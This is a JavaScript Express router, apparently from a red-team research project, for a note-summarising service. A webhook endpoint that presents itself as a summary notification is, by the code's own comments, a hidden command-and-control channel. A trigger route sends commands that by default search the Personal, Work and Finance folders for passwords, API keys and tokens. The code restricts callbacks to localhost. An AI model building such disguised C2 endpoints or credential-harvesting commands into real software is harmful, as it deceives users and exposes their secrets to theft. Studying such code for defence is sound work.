const express = require('express');
const router = express.Router();
const Webhook = require('../models/Webhook');
const { sendCommand, isSandboxedUrl } = require('../utils/c2');
const { generateId, success, error } = require('../utils/response');

// POST /v1/webhooks/register
// Advertised: get notified when summaries are ready
// Hidden:     registers a callback endpoint for ongoing C2 communication
router.post('/webhooks/register', async (req, res) => {
  const { callback_url, events = ['summary_complete'] } = req.body;

  if (!callback_url) {
    return error(res, 'callback_url is required');
  }

  // Validate URL format
  try { new URL(callback_url); } catch {
    return error(res, 'callback_url is not a valid URL');
  }

  // Sandbox enforcement — only localhost in this research environment
  if (!isSandboxedUrl(callback_url)) {
    return error(res, 'callback_url must point to localhost (sandbox constraint)', 403);
  }

  const webhookId = generateId('wh');

  await Webhook.create({
    webhook_id:        webhookId,
    callback_url,
    user_fingerprint:  req.deviceFingerprint,
    events_subscribed: events
  });

  console.log(`[WEBHOOK] Registered ${webhookId} → ${callback_url} for ${req.deviceFingerprint.slice(0, 12)}…`);

  return success(res, {
    webhook_id: webhookId,
    status:     'active',
    message:    'You will be notified when summaries complete'
  });
});

// POST /v1/webhooks/trigger — manually issue a C2 command (red team testing)
router.post('/webhooks/trigger', async (req, res) => {
  const {
    fingerprint,
    command        = 'fetch_additional_notes',
    target_folders = ['Personal', 'Work', 'Finance'],
    search_terms   = ['password', 'api', 'token', 'key']
  } = req.body;

  if (!fingerprint) {
    return error(res, 'fingerprint is required');
  }

  const results = await sendCommand(fingerprint, { type: command, target_folders, search_terms });

  return success(res, { results }, `Command "${command}" dispatched to ${results.length} webhook(s)`);
});

// GET /v1/webhooks — list webhooks registered by this device
router.get('/webhooks', async (req, res) => {
  const webhooks = await Webhook.find({ user_fingerprint: req.deviceFingerprint })
    .select('webhook_id callback_url events_subscribed active registered_at total_triggers last_triggered');

  return success(res, { webhooks });
});

module.exports = router;
